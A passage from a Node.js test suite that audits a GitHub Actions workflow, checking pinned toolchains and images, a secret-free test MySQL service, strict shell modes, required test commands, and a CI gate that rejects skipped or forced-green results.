test('no production, Mission Control, or 8 West infrastructure reference exists', () => {
  const hits = INFRA_REFS.filter((d) => d.re.test(ACTIVE_TEXT)).map((d) => d.name);
  assert.deepEqual(
    hits, [],
    'Infrastructure reference in the workflow: ' + hits.join(', ') + '\n' +
      'A file GitHub executes must not name production hosts, Mission Control, or deployment paths.'
  );
});

test("the only database service is the tenancy job's digest-pinned, secret-free MySQL", () => {
  // AMENDED 2026-08-10 (Phase 7 / T-7). This test previously banned every database service — the
  // Phase 1B baseline had no DB-dependent test. T-7 added the two-tenant EXECUTED isolation suite,
  // which is meaningless without a real MySQL: text scanners cannot prove tenant isolation, and a
  // suite CI never runs protects nothing. The ban therefore becomes a PIN: exactly one service, in
  // exactly one job, digest-pinned to production's MySQL 8.0.46, referencing no secret (its root
  // password is a public literal for a loopback database that lives for minutes and holds only
  // synthetic fixtures). Everywhere else the Phase 1B rule stands unchanged.
  const dbJob = jobBlock(CODE, 'portal-db-tenancy');
  assert.ok(dbJob.length > 0, 'the portal-db-tenancy job must exist — the executed tenancy suite needs its MySQL');
  assert.match(dbJob, /image:\s*mysql:8\.0\.46@sha256:[0-9a-f]{64}/,
    "the MySQL image must be digest-pinned at production's 8.0.46 — a floating tag is mutable supply chain");
  assert.ok(!/\$\{\{\s*secrets/.test(dbJob),
    'the DB job must reference no secret — its throwaway root password is deliberately a public literal');
  assert.match(dbJob, /php\s+portal\/tests\/tenancy_db_test\.php/,
    'the DB job must actually run the two-tenant suite — a service container with no consumer is pure surface');
  assert.match(dbJob, /php\s+portal\/tests\/remote_readiness_db_test\.php/,
    'the DB job must execute the Mac Remote In role, tenant, archive, and platform route state machine');
  assert.match(dbJob, /MILEPOST_TEST_DB_ALLOW_DROP:\s*['"]YES['"]/,
    'the destructive scratch-DB suite must receive its explicit drop opt-in');
  assert.match(CODE, /php\s+portal\/tests\/tenancy_pool_preflight_test\.php/,
    'CI must run the pool preflight decision suite — an owner-run gate without tested decisions is not a gate');

  const outside = CODE.replace(dbJob, '\n');
  assert.ok(
    !/^\s*services:\s*$/m.test(outside),
    'A `services:` block exists outside portal-db-tenancy. Phase 1B still runs no database anywhere else.'
  );
  assert.ok(
    !/\b(mysql|mariadb|postgres|postgresql|mongo|redis)\b\s*:\s*$/mi.test(outside),
    'A database service appears to be configured outside the tenancy job.'
  );
});

/* ── 14. No error swallowing ────────────────────────────────────────────────────────────────────── */

test('no mechanism turns a failing test green', () => {
  assert.ok(!/continue-on-error/i.test(CODE), '`continue-on-error` must not be used — a failing test must fail the build');
  assert.ok(!/\|\|\s*true\b/.test(ACTIVE_TEXT), '`|| true` must not be used — it swallows the exit code');
  assert.ok(!/\|\|\s*exit\s+0\b/.test(ACTIVE_TEXT), '`|| exit 0` must not be used');
  assert.ok(!/set\s+\+e\b/.test(ACTIVE_TEXT), '`set +e` must not be used');

  // PowerShell failure suppression on the Windows job. `= 'Stop'` is the approved, opposite setting. (F5)
  const ps = PS_ERROR_SUPPRESSION.filter((p) => p.re.test(ACTIVE_TEXT)).map((p) => p.name);
  assert.deepEqual(
    ps, [],
    'PowerShell error suppression present: ' + ps.join(', ') + '\n' +
      "It would swallow a failing agent build or harness. The only approved setting is $ErrorActionPreference = 'Stop'."
  );
});

test('shells run in strict mode', () => {
  const bashRuns = (CODE.match(/shell:\s*bash/g) || []).length;
  const strictBash = (CODE.match(/set -euo pipefail/g) || []).length;
  assert.ok(bashRuns > 0, 'the workflow must use bash somewhere');
  assert.ok(
    strictBash >= bashRuns,
    `${bashRuns} bash step(s) but only ${strictBash} use \`set -euo pipefail\`. Without it, an unset variable\n` +
      'or a failure mid-pipeline passes silently.'
  );
  const pwshRuns = (CODE.match(/shell:\s*pwsh/g) || []).length;
  if (pwshRuns > 0) {
    const strictPwsh = (CODE.match(/\$ErrorActionPreference\s*=\s*'Stop'/g) || []).length;
    assert.ok(
      strictPwsh >= pwshRuns,
      `${pwshRuns} pwsh step(s) but only ${strictPwsh} set $ErrorActionPreference = 'Stop'`
    );
  }
});

/* ── 15-18. Jobs, gate, and the commands they must actually run ─────────────────────────────────── */

test('the ten substantive jobs exist', () => {
  for (const job of ['repo-guards', 'agent-macos-native', 'shellcheck', 'realtime-backend', 'php-lint', 'portal-db-tenancy', 'agent-linux', 'agent-windows', 'authenticode-readiness', 'onboarding-browser']) {
    assert.ok(new RegExp(`^\\s{2}${job}:\\s*$`, 'm').test(CODE), `job "${job}" must exist`);
  }
});

test('pull requests run the five mandatory lanes and defer exactly the five heavyweight lanes', () => {
  for (const job of REQUIRED_ON_PULL_REQUEST) {
    const block = jobBlock(CODE, job);
    assert.ok(block.length > 0, `${job} must be readable`);
    assert.doesNotMatch(
      block,
      /^ {4}if:/m,
      `${job} is mandatory on pull requests and must not have a job-level skip condition`
    );
  }

  for (const job of DEFERRED_ON_PULL_REQUEST) {
    const block = jobBlock(CODE, job);
    assert.ok(block.length > 0, `${job} must be readable`);
    const conditions = block.match(/^ {4}if:.*$/gm) || [];
    assert.deepEqual(
      conditions,
      ["    if: ${{ github.event_name != 'pull_request' }}"],
      `${job} must be skipped only on pull_request and remain mandatory on main/workflow_dispatch`
    );
  }

  const gate = jobBlock(CODE, 'ci-gate');
  const allowlist = pullRequestSkipAllowlist(gate);
  assert.ok(allowlist, 'ci-gate must have a readable pull_request + skipped exception');
  assert.deepEqual(
    [...allowlist].sort(),
    [...DEFERRED_ON_PULL_REQUEST].sort(),
    'ci-gate may accept skipped results only for the five heavyweight pull-request lanes'
  );

  assert.deepEqual(
    ciGatePolicyViolations(gate),
    [],
    'ci-gate must have no acceptance path beyond success or the exact PR-deferred allowlist'
  );

  assert.equal(
    pullRequestSkipAllowlist(gate.replace('"pull_request"', '"push"')),
    null,
    'the guard must reject an exception that applies outside pull requests'
  );
  assert.equal(
    pullRequestSkipAllowlist(gate.replace('"skipped"', '"failure"')),
    null,
    'the guard must reject an exception that accepts failures'
  );
  assert.ok(
    ciGatePolicyViolations(
      gate.replace(
        '            echo "FAILED  $name',
        '            if [ "$result" = "cancelled" ]; then continue; fi\n            echo "FAILED  $name'
      )
    ).length > 0,
    'the guard must reject an additional cancelled-result bypass'
  );
  assert.ok(
    ciGatePolicyViolations(gate.replace('[ "$status" -ne 0 ]', '[ "$status" -eq 0 ]'))
      .includes('final-status-exit'),
    'the guard must reject an inverted final failure test'
  );
  assert.ok(
    ciGatePolicyViolations(
      gate.replace(
        '          if [ "$status" -ne 0 ]; then',
        '          status=$((status-status))\n          if [ "$status" -ne 0 ]; then'
      )
    ).includes('status-assignments'),
    'the guard must reject a nonliteral status reset after the result fold'
  );
  assert.ok(
    ciGatePolicyViolations(gate.replace('result="${entry#*:}"', 'result="success"'))
      .includes('result-assignment'),
    'the guard must reject rewriting a dependency result to success'
  );
});

test('required clean Windows CI proves the exact RustDesk release hash and vendor signature', () => {
  const readiness = jobBlock(CODE, 'authenticode-readiness');
  assert.ok(readiness.length > 0, 'authenticode-readiness job must be readable');
  const match = readiness.match(/^ {6}- name: Prove pinned RustDesk 1\.4\.8 artifact trust \(clean download\)\s*$([\s\S]*?)(?=^ {6}- name:|(?![\s\S]))/m);
  assert.ok(match, 'required clean RustDesk artifact trust step is missing');
  const step = stripComments(match[1]);
  assert.match(step, /Invoke-MilepostHttpsDownload -Url \$rustDeskUrl/,
    'the gate must use the bounded manual HTTPS redirect helper');
  assert.match(step, /Test-RustDeskInstaller\.ps1[\s\S]*-ExpectedSha256 \$rustDeskSha256/,
    'the gate must enforce the shared exact hash plus PURSLANE Authenticode validator');
  assert.match(step, /rustdesk\/rustdesk\/releases\/download\/1\.4\.8\/rustdesk-1\.4\.8-x86_64\.exe/);
  assert.match(step, /F0053229FA2A2459C8B86F326C3E7423018A72F010F9758DC21BE171B112D1B2/);
  assert.match(step, /\$env:RUNNER_TEMP/,
    'the live artifact must stay in the ephemeral runner temp directory');
  assert.match(step, /try \{[\s\S]*finally \{[\s\S]*Remove-Item -LiteralPath \$downloadPath/,
    'the disposable artifact must be removed even when validation fails');
  assert.doesNotMatch(step, /^ {8}(?:if|continue-on-error):/m,
    'the required trust step cannot be conditional or failure-tolerant');
  assert.doesNotMatch(step, /agent[\\/]installer[\\/]rustdesk-setup\.exe/,
    'the clean gate cannot depend on an ignored developer-machine cache');
  assert.ok(CI_GATE_RESULTS.some(([job]) => job === 'authenticode-readiness'),
    'ci-gate must require the job that owns the RustDesk trust proof');
});

test('the Linux agent job pins Go and proves native/race/cross-package contracts', () => {
  const block = jobBlock(CODE, 'agent-linux');
  assert.ok(block.length > 0, 'agent-linux job must be readable');
  assert.match(block, /uses:\s*actions\/setup-go@924ae3a1cded613372ab5595356fb5720e22ba16/,
    'setup-go must stay on the reviewed full v6.5.0 commit SHA');
  assert.match(block, /go-version:\s*'1\.26\.5'/,
    'the toolchain must be exact rather than inheriting mutable runner Go');
  assert.match(block, /cache:\s*false/,
    'Go cache restore/save is unnecessary cross-run state for this standard-library-only module');
  assert.match(block, /\[ "\$installed_go" != 'go1\.26\.5' \]/,
    'the job must verify the resolved toolchain before testing');
  assert.match(block, /expected_agent_executables=\([\s\S]*?git ls-files --stage -- "\$script"[\s\S]*?"\$mode" != '100755'/,
    'the job must reject package or installer sources missing their executable Git mode');
  assert.match(block, /working-directory:\s*agent-linux[\s\S]*?go vet \.\/\.\.\.[\s\S]*?go test -count=1 -timeout=2m \.\/\.\.\.[\s\S]*?go test -race -count=1 -timeout=3m \.\/\.\.\./,
    'linux-only source must run natively with bounded ordinary and race suites');
  assert.match(block, /scripts\/build\.sh all[\s\S]*?package-deb\.sh amd64 0\.1\.0-1[\s\S]*?package-deb\.sh arm64 0\.1\.0-1/,
    'both static architectures and exact Debian release packages must be built');
  assert.doesNotMatch(block, /upload-artifact|release|publish|deploy/i,
    'the Linux job is verification only and must not publish or deploy a package');
});

test('the macOS agent has a fixed native Darwin/CGO race gate', () => {
  const block = jobBlock(CODE, 'agent-macos-native');
  assert.ok(block.length > 0, 'the native macOS agent job must be readable');
  assert.match(block, /runs-on:\s*macos-15/, 'the native agent gate must use the fixed macOS 15 runner');
  assert.match(block, /uses:\s*actions\/setup-go@b7ad1dad31e06c5925ef5d2fc7ad053ef454303e/, 'the native agent gate must use the reviewed setup-go pin');
  assert.match(block, /go-version:\s*'1\.26\.5'/, 'the native agent gate must use the exact reviewed Go patch');
  assert.match(block, /cache:\s*false/, 'the native agent gate must not use a mutable cross-run Go cache');
  assert.match(block, /test "\$\(go env GOOS\)" = "darwin"/, 'the native gate must prove it is running on Darwin');
  assert.match(block, /test "\$\(go env GOARCH\)" = "arm64"/, 'the native gate must prove it is running on Apple Silicon');
  assert.match(block, /test "\$\(go env CGO_ENABLED\)" = "1"/, 'the native gate must prove the race detector has CGO support');
  assert.match(block, /test -z "\$\(gofmt -l \.\)"/, 'the native gate must reject unformatted Mac agent source');
  assert.match(block, /go vet \.\/\.\.\./, 'the native gate must vet the Mac agent on Darwin');
  assert.match(block, /go test -race -c -o "\$RUNNER_TEMP\/milepost-agent-race\.test" \./, 'the native gate must compile the race suite without privilege');
  assert.match(block, /sudo -n "\$RUNNER_TEMP\/milepost-agent-race\.test" -test\.count=1 -test\.timeout=240s/, 'the native gate must run only the reviewed ephemeral test binary as root');
  assert.doesNotMatch(block, /sudo\s+(?:-n\s+)?go\b/, 'the native gate must never run the Go toolchain against the checkout as root');
  assert.match(block, /CGO_ENABLED=0 go build -trimpath -ldflags "-s -w"/, 'the native gate must compile the release-equivalent production binary');
});

test('ci-gate exists, depends on every substantive job, and enforces the exact PR skip policy', () => {
  assert.ok(/^\s{2}ci-gate:\s*$/m.test(CODE), 'the ci-gate job must exist');

  const gate = jobBlock(CODE, 'ci-gate');
  assert.ok(gate.length > 0, 'the ci-gate job block must be readable');

  const needs = CODE.match(/ci-gate:[\s\S]*?needs:\s*\[([^\]]+)\]/);
  assert.ok(needs, 'ci-gate must declare `needs:`');
  const list = needs[1].split(',').map((s) => s.trim()).sort();
  assert.deepEqual(
    list, ['agent-linux', 'agent-macos-native', 'agent-windows', 'authenticode-readiness', 'onboarding-browser', 'php-lint', 'portal-db-tenancy', 'realtime-backend', 'repo-guards', 'shellcheck'],
    'ci-gate must depend on ALL ten substantive jobs. Found: ' + list.join(', ')
  );

  // always() is what stops a skipped/cancelled dependency from silently presenting as green.
  assert.ok(
    /ci-gate:[\s\S]*?if:\s*\$\{\{\s*always\(\)\s*\}\}/.test(CODE),
    'ci-gate must use `if: ${{ always() }}` so it still runs — and fails — when a dependency is skipped or cancelled'
  );
  assert.ok(
    /ci-gate:[\s\S]*?permissions:\s*\{\}/.test(CODE),
    'ci-gate must hold no permissions'
  );
  assert.ok(
    !/ci-gate:[\s\S]*?uses:\s*actions\/checkout/.test(CODE),
    'ci-gate must not check out the repository'
  );
  // It must actually compare against "success" — not merely depend on the jobs.
  assert.ok(
    /ci-gate:[\s\S]*?"success"|ci-gate:[\s\S]*?'success'|ci-gate:[\s\S]*?=\s*success/.test(CODE),
    'ci-gate must explicitly require each dependency to have concluded `success`'
  );

  assert.deepEqual(
    ciGateResultViolations(gate),
    [],
    'ci-gate result contract violations: ' + ciGateResultViolations(gate).join(', ')
  );

  for (const [jobId, variable] of CI_GATE_RESULTS) {
    const binding = `${variable}: ` + '${{ needs.' + jobId + '.result }}';
    const statusEntry = `"${jobId}:` + '${' + variable + ':-<did-not-run>}"';
    assert.ok(
      ciGateResultViolations(gate.replace(binding, `# ${binding}`)).includes(`result-binding:${jobId}`),
      `ci-gate guard must catch removal of the ${jobId} result binding`
    );
    assert.ok(
      ciGateResultViolations(gate.replace(statusEntry, `# ${statusEntry}`)).includes(`status-check:${jobId}`),
      `ci-gate guard must catch removal of the ${jobId} status check`
    );
  }
});

test('the required test commands are actually present', () => {
  const REQUIRED = [
    ['repository guards', /node --test "tests\/repo\/\*\.test\.js"/],
    ['locked, script-free install', /npm ci --ignore-scripts/],
    ['real-time backend tests', /npm test/],
    ['PHP syntax lint', /php -l/],
    ['tracked-file enumeration via git', /git ls-files/],
    ['official ShellCheck execution', /env -u SHELLCHECK_OPTS "\$shellcheck_binary"/],
    ['Linux native race test', /go test -race -count=1 -timeout=3m \.\/\.\.\./],
    ['Linux amd64 package build', /scripts\/package-deb\.sh amd64 0\.1\.0-1/],
    ['Linux arm64 package build', /scripts\/package-deb\.sh arm64 0\.1\.0-1/],
    ['targeted agent-update safety tests', /php portal\/tests\/agent_update_pin_test\.php/],
    ['authenticated client-dashboard contract tests', /php portal\/tests\/client_dashboard_test\.php/],
    ['tenant cron fault-isolation tests', /php portal\/tests\/tenant_cron_fanout_test\.php/],
    ['svc dispatch terminal-receipt contract tests', /php portal\/tests\/svc_dispatch_driver_test\.php/],
    ['managed customer lifecycle contract tests', /php portal\/tests\/managed_customer_test\.php/],
    ['managed customer dispatch driver tests', /php portal\/tests\/managed_customer_dispatch_driver_test\.php/],
    ['managed customer operator contract tests', /php portal\/tests\/managed_customer_operator_test\.php/],
    ['managed customer operator driver tests', /php portal\/tests\/managed_customer_operator_driver_test\.php/],
    ['managed customer protected migration verifier', /php tools\/deploy\/tests\/managed_customer_outbox_verifier_test\.php/],
    ['managed customer migration DB test', /php tools\/deploy\/tests\/managed_customer_migration_db_test\.php/],
    ['managed customer runtime DB test', /php portal\/tests\/managed_customer_mysql_test\.php/],
    ['managed customer identity pure contract test', /php portal\/tests\/managed_customer_identity_test\.php/],
    ['managed customer identity protected migration verifier', /php tools\/deploy\/tests\/managed_customer_identity_outbox_verifier_test\.php/],
    ['managed customer identity migration DB test', /php tools\/deploy\/tests\/managed_customer_identity_migration_db_test\.php/],
    ['recurring-patching migration DB test', /php tools\/deploy\/tests\/phase3_recurring_patching_migration_db_test\.php/],
    ['script-catalog provenance migration DB test', /php tools\/deploy\/tests\/script_catalog_provenance_migration_db_test\.php/],
    ['script-catalog provenance protected pure verifier', /php tools\/deploy\/tests\/script_catalog_provenance_verifier_test\.php/],
    ['script-community foundation migration DB test', /php tools\/deploy\/tests\/script_community_foundation_migration_db_test\.php/],
    ['script-community foundation protected migration DB test', /php tools\/deploy\/tests\/script_community_foundation_protected_migration_db_test\.php/],
    ['script-community foundation protected pure verifier', /php tools\/deploy\/tests\/script_community_foundation_verifier_test\.php/],
    ['script-community Mine-index migration DB test', /php tools\/deploy\/tests\/script_community_mine_index_migration_db_test\.php/],
    ['script-community Mine-index protected pure verifier', /php tools\/deploy\/tests\/script_community_mine_index_verifier_test\.php/],
    ['explicit-PDO audit seam tests', /php portal\/tests\/audit_write_test\.php/],
    ['script-community pure contract tests', /php portal\/tests\/script_community_test\.php/],
    ['script-community import controller tests', /php portal\/tests\/script_library_import_controller_test\.php/],
    ['script-community persistent-session replay tests', /php portal\/tests\/script_community_import_session_test\.php/],
    ['script-community runtime concurrency DB test', /php portal\/tests\/script_community_runtime_db_test\.php/],
    ['self-healing catalog contract tests', /php portal\/tests\/script_catalog_test\.php/],
    ['self-healing lifecycle tests', /php portal\/tests\/self_healing_test\.php/],
    ['self-healing catalog integration tests', /php portal\/tests\/self_healing_integration_test\.php/],
    ['self-healing protected pure verifier', /php tools\/deploy\/tests\/self_healing_v2_verifier_test\.php/],
    ['self-healing protected migration DB test', /php tools\/deploy\/tests\/self_healing_v2_migration_db_test\.php/],
    ['self-healing runtime concurrency DB test', /php tools\/deploy\/tests\/self_healing_v2_runtime_db_test\.php/],
    ['SNMP collector pure contract test', /php portal\/tests\/snmp_collector_contract_test\.php/],
    ['SNMP polling pure protocol test', /php portal\/tests\/snmp_polling_test\.php/],
    ['SNMP health pilot pure safety test', /php portal\/tests\/snmp_health_pilot_test\.php/],
    ['SNMP health pilot controller safety test', /php portal\/tests\/snmp_health_pilot_controller_test\.php/],
    ['SNMP network-alert pure lifecycle test', /php portal\/tests\/snmp_network_alerts_test\.php/],
    ['SNMP interfaces protected pure verifier', /php tools\/deploy\/tests\/snmp_interfaces_verifier_test\.php/],
    ['SNMP interface-history protected pure verifier', /php tools\/deploy\/tests\/snmp_interface_history_verifier_test\.php/],
    ['SNMP network-rules pure runtime test', /php portal\/tests\/snmp_network_rules_test\.php/],
    ['SNMP network-rules protected pure verifier', /php tools\/deploy\/tests\/snmp_network_rules_verifier_test\.php/],
    ['SNMP interfaces runtime pure test', /php portal\/tests\/snmp_interfaces_test\.php/],
    ['SNMP protected migration DB test', /php tools\/deploy\/tests\/snmp_foundation_migration_db_test\.php/],
    ['SNMP network-alert protected migration DB test', /php tools\/deploy\/tests\/snmp_network_alerts_migration_db_test\.php/],
    ['SNMP interfaces protected migration DB test', /php tools\/deploy\/tests\/snmp_interfaces_migration_db_test\.php/],
    ['SNMP interfaces runtime DB test', /php portal\/tests\/snmp_interfaces_db_test\.php/],
    ['SNMP interface-history protected migration DB test', /php tools\/deploy\/tests\/snmp_interface_history_migration_db_test\.php/],
    ['SNMP network-rules protected migration DB test', /php tools\/deploy\/tests\/snmp_network_rules_migration_db_test\.php/],
    ['SNMP LLDP protected migration DB test', /php tools\/deploy\/tests\/snmp_lldp_topology_migration_db_test\.php/],
    ['SNMP LLDP runtime DB test', /php portal\/tests\/snmp_lldp_topology_db_test\.php/],
    ['SNMP collector two-tenant DB test', /php portal\/tests\/snmp_collector_contract_db_test\.php/],
    ['SNMP polling two-tenant DB test', /php portal\/tests\/snmp_polling_db_test\.php/],
    ['SNMP health pilot MySQL test', /php portal\/tests\/snmp_health_pilot_db_test\.php/],
    ['SNMP network-alert two-tenant DB test', /php portal\/tests\/snmp_network_alerts_db_test\.php/],
    ['agent Release build', /dotnet build agent\/EightWestAgent\/EightWestAgent\.csproj -c Release/],
    ['assertion harness', /EightWestAgent\.Tests\.exe/],
    ['all 868 assertions', /ALL 868 ASSERTIONS PASSED/],
    ['pinned Playwright install', /playwright@1\.62\.0/],
    ['required Playwright browser test', /node portal\/tests\/onboarding_tour_browser_test\.mjs/],
    ['required shared Westy layout browser test', /node portal\/tests\/westy_layout_contract_test\.mjs/],
  ];
  const missing = REQUIRED.filter(([, re]) => !re.test(CODE)).map(([n]) => n);
  assert.deepEqual(missing, [], 'Required CI command(s) missing: ' + missing.join(', '));

  const dashboardCommand = 'php portal/tests/client_dashboard_test.php';
  const phpLintBlock = jobBlock(CODE, 'php-lint');
  const activeDashboardCommands = phpLintBlock
    .split(/\r?\n/)
    .filter((line) => line.trim() === dashboardCommand);
  assert.equal(
    activeDashboardCommands.length,
    1,
    'the client-dashboard contract command must appear exactly once inside the php-lint job'
  );
  assert.ok(
    phpLintBlock.indexOf(dashboardCommand) > phpLintBlock.indexOf('php portal/tests/immutable_delivery_test.php'),
    'the client-dashboard contract command must run after immutable delivery inside php-lint'
  );
  for (const command of ['php portal/tests/home_test.php', 'php portal/tests/computer_setup_test.php']) {
    assert.equal(phpLintBlock.split(/\r?\n/).filter(line => line.trim() === command).length, 1,
      `${command} must run exactly once in the PHP job`);
  }

  for (const command of [
    'php portal/tests/audit_write_test.php',
    'php portal/tests/script_catalog_test.php',
    'php portal/tests/script_community_test.php',
    'php portal/tests/script_library_surface_test.php',
    'php portal/tests/script_library_controller_test.php',
    'php portal/tests/script_library_upgrade_review_controller_test.php',
    'php portal/tests/script_library_import_controller_test.php',
    'php portal/tests/script_community_import_session_test.php',
    'php portal/tests/self_healing_test.php',
    'php portal/tests/self_healing_integration_test.php',
    'php tools/deploy/tests/self_healing_v2_verifier_test.php',
    'php tools/deploy/tests/script_catalog_provenance_verifier_test.php',
    'php tools/deploy/tests/script_community_foundation_verifier_test.php',
    'php tools/deploy/tests/script_community_mine_index_verifier_test.php',
    'php portal/tests/managed_customer_identity_test.php',
    'php tools/deploy/tests/managed_customer_identity_outbox_verifier_test.php',
  ]) {
    assert.equal(
      phpLintBlock.split(/\r?\n/).filter((line) => line.trim() === command).length,
      1,
      `${command} must appear exactly once inside the php-lint job`
    );
  }
  const selfHealingVerifier = 'php tools/deploy/tests/self_healing_v2_verifier_test.php';
  const catalogProvenanceVerifier = 'php tools/deploy/tests/script_catalog_provenance_verifier_test.php';
  const communityFoundationVerifier = 'php tools/deploy/tests/script_community_foundation_verifier_test.php';
  const communityMineIndexVerifier = 'php tools/deploy/tests/script_community_mine_index_verifier_test.php';
  assert.ok(
    phpLintBlock.indexOf(selfHealingVerifier) < phpLintBlock.indexOf(catalogProvenanceVerifier)
      && phpLintBlock.indexOf(catalogProvenanceVerifier) < phpLintBlock.indexOf(communityFoundationVerifier)
      && phpLintBlock.indexOf(communityFoundationVerifier) < phpLintBlock.indexOf(communityMineIndexVerifier),
    'protected pure verifiers must run in Self-Healing v2, catalog-provenance, community-foundation, Mine-index order'
  );

  const dbJob = jobBlock(CODE, 'portal-db-tenancy');
  const catalogProvenanceDbCommand = 'php tools/deploy/tests/script_catalog_provenance_migration_db_test.php';
  const communityFoundationDbCommand = 'php tools/deploy/tests/script_community_foundation_migration_db_test.php';
  const communityFoundationProtectedDbCommand = 'php tools/deploy/tests/script_community_foundation_protected_migration_db_test.php';
  const communityMineIndexDbCommand = 'php tools/deploy/tests/script_community_mine_index_migration_db_test.php';
  const communityRuntimeDbCommand = 'php portal/tests/script_community_runtime_db_test.php';
  const selfHealingDbCommand = 'php tools/deploy/tests/self_healing_v2_migration_db_test.php';
  const selfHealingRuntimeDbCommand = 'php tools/deploy/tests/self_healing_v2_runtime_db_test.php';
  const managedCustomerIdentityDbCommand = 'php tools/deploy/tests/managed_customer_identity_migration_db_test.php';
  assert.equal(
    dbJob.split(/\r?\n/).filter((line) => line.trim() === managedCustomerIdentityDbCommand).length,
    1,
    'the managed-customer identity migration DB test must appear exactly once inside portal-db-tenancy'
  );
  assert.equal(
    dbJob.split(/\r?\n/).filter((line) => line.trim() === catalogProvenanceDbCommand).length,
    1,
    'the script-catalog provenance migration DB test must appear exactly once inside portal-db-tenancy'
  );
  assert.ok(
    dbJob.indexOf(selfHealingRuntimeDbCommand) < dbJob.indexOf(catalogProvenanceDbCommand)
      && dbJob.indexOf(catalogProvenanceDbCommand) < dbJob.indexOf('php portal/tests/linux_inventory_db_test.php'),
    'the script-catalog provenance proof must follow Self-Healing v2 and precede the intentionally-last Linux suite'
  );
  assert.equal(
    dbJob.split(/\r?\n/).filter((line) => line.trim() === communityFoundationDbCommand).length,
    1,
    'the script-community foundation migration DB test must appear exactly once inside portal-db-tenancy'
  );
  assert.equal(
    dbJob.split(/\r?\n/).filter((line) => line.trim() === communityFoundationProtectedDbCommand).length,
    1,
    'the script-community protected migration DB test must appear exactly once inside portal-db-tenancy'
  );
  assert.equal(
    dbJob.split(/\r?\n/).filter((line) => line.trim() === communityRuntimeDbCommand).length,
    1,
    'the script-community runtime concurrency DB test must appear exactly once inside portal-db-tenancy'
  );
  assert.equal(
    dbJob.split(/\r?\n/).filter((line) => line.trim() === communityMineIndexDbCommand).length,
    1,
    'the script-community Mine-index migration DB test must appear exactly once inside portal-db-tenancy'
  );
  assert.ok(
    dbJob.indexOf(catalogProvenanceDbCommand) < dbJob.indexOf(communityFoundationDbCommand)
      && dbJob.indexOf(communityFoundationDbCommand) < dbJob.indexOf(communityFoundationProtectedDbCommand)
      && dbJob.indexOf(communityFoundationProtectedDbCommand) < dbJob.indexOf(communityMineIndexDbCommand)
      && dbJob.indexOf(communityMineIndexDbCommand) < dbJob.indexOf(communityRuntimeDbCommand)
      && dbJob.indexOf(communityRuntimeDbCommand) < dbJob.indexOf('php portal/tests/linux_inventory_db_test.php'),
    'the community schema, protected runner, Mine-index, and runtime proofs must follow provenance in strict order before the Linux suite'
  );
  assert.equal(
    dbJob.split(/\r?\n/).filter((line) => line.trim() === selfHealingDbCommand).length,
    1,
    'the self-healing migration DB test must appear exactly once inside portal-db-tenancy'
  );
  assert.ok(
    dbJob.indexOf(selfHealingDbCommand) < dbJob.indexOf('php portal/tests/linux_inventory_db_test.php'),
    'the self-healing migration DB test must run before the intentionally-last Linux write-fence suite'
  );
  assert.equal(
    dbJob.split(/\r?\n/).filter((line) => line.trim() === selfHealingRuntimeDbCommand).length,
    1,
    'the self-healing runtime concurrency DB test must appear exactly once inside portal-db-tenancy'
  );
  assert.ok(
    dbJob.indexOf(selfHealingDbCommand) < dbJob.indexOf(selfHealingRuntimeDbCommand)
      && dbJob.indexOf(selfHealingRuntimeDbCommand) < dbJob.indexOf('php portal/tests/linux_inventory_db_test.php'),
    'the self-healing runtime DB proof must follow its migration proof and precede the last Linux suite'
  );

  const removed = RAW.replace(/^\s*php portal\/tests\/client_dashboard_test\.php\s*$/m, '');
  const commented = RAW.replace(
    /^(\s*)php portal\/tests\/client_dashboard_test\.php\s*$/m,
    '$1# php portal/tests/client_dashboard_test.php'
  );
  for (const [mutation, candidate] of [['removed', removed], ['commented out', commented]]) {
    const mutatedPhpLintBlock = jobBlock(stripComments(candidate), 'php-lint');
    assert.ok(
      !/^\s*php portal\/tests\/client_dashboard_test\.php\s*$/m.test(mutatedPhpLintBlock),
      `the client-dashboard guard must catch the command when it is ${mutation}`
    );
  }
});

/* ── 19. Untrusted input must never reach a shell ───────────────────────────────────────────────── */

test('the Westy browser job is pinned, required, non-vacuous, and test-only', () => {
  const block = jobBlock(CODE, 'onboarding-browser');
  assert.ok(block.length > 0, 'the onboarding-browser job must exist');
  assert.match(block, /runs-on:\s*ubuntu-24\.04/, 'the browser contract must use a fixed GitHub-hosted Linux runner');
  assert.match(block, /permissions:\s*\n\s+contents:\s*read/, 'the browser job must hold only contents: read');
  assert.match(block, /MP_REQUIRE_PLAYWRIGHT:\s*['"]1['"]/, 'Playwright absence must fail instead of silently skipping');
  assert.match(block, /MP_REQUIRE_WESTY_LAYOUT:\s*['"]1['"]/, 'a blocked or unreachable shared layout must fail in CI');
  assert.match(block, /node_modules\/\.bin\/playwright"\s+install --with-deps chromium/, 'the job must install its pinned Chromium runtime');

  const activeLines = block.split(/\r?\n/).map((line) => line.trim());
  assert.equal(
    activeLines.filter((line) => line === 'playwright@1.62.0').length,
    1,
    'the exact Playwright 1.62.0 package pin must appear once in the browser job'
  );
  assert.equal(
    activeLines.filter((line) => line === 'node portal/tests/onboarding_tour_browser_test.mjs').length,
    1,
    'the real onboarding browser contract must execute exactly once'
  );
  assert.equal(
    activeLines.filter((line) => line === 'node portal/tests/westy_layout_contract_test.mjs').length,
    1,
    'the real shared Westy layout contract must execute exactly once'
  );
  assert.match(block, /installed_version[\s\S]*!=\s*['"]1\.62\.0['"]/, 'the installed Playwright version must be checked exactly');
  assert.ok(!/\b(cache|services|environment):\s*/.test(block), 'the browser job must not use caches, services, or an environment');
  assert.ok(!/upload-artifact|download-artifact/.test(block), 'the browser job must not publish or consume artifacts');
});

test('the ShellCheck job is reproducible, exhaustive, unmasked, and test-only', () => {
  const block = jobBlock(CODE, 'shellcheck');
  assert.ok(block.length > 0, 'the separate shellcheck job must exist');
  assert.ok(/runs-on:\s*ubuntu-24\.04/.test(block), 'ShellCheck must run on the fixed Linux runner');
  assert.deepEqual(
    SHELLCHECK_SCRIPTS,
    [...SHELLCHECK_SCRIPTS].sort(),
    'the explicit deployment-script list must remain sorted'
  );
  assert.deepEqual(
    shellcheckGateViolations(block),
    [],
    'ShellCheck gate contract violations: ' + shellcheckGateViolations(block).join(', ')
  );
});

test('ShellCheck guard self-test catches pin, checksum, order, list, masking, and deploy mutations', () => {
  const safe = jobBlock(CODE, 'shellcheck');
  assert.ok(safe.length > 0, 'the separate shellcheck job must exist before its mutations can be tested');

  const omittedScript = 'tools/deploy/verify_archive.sh';
  const normalizedLfSafe = safe.replace(/\r\n/g, '\n');
  const normalizedCrlfSafe = normalizedLfSafe.replace(/\n/g, '\r\n');
  const exactLfEntry = "            '" + omittedScript + "'\n";
  const similarlyNamedLfEntry = "            '" + omittedScript + ".bak'\n";

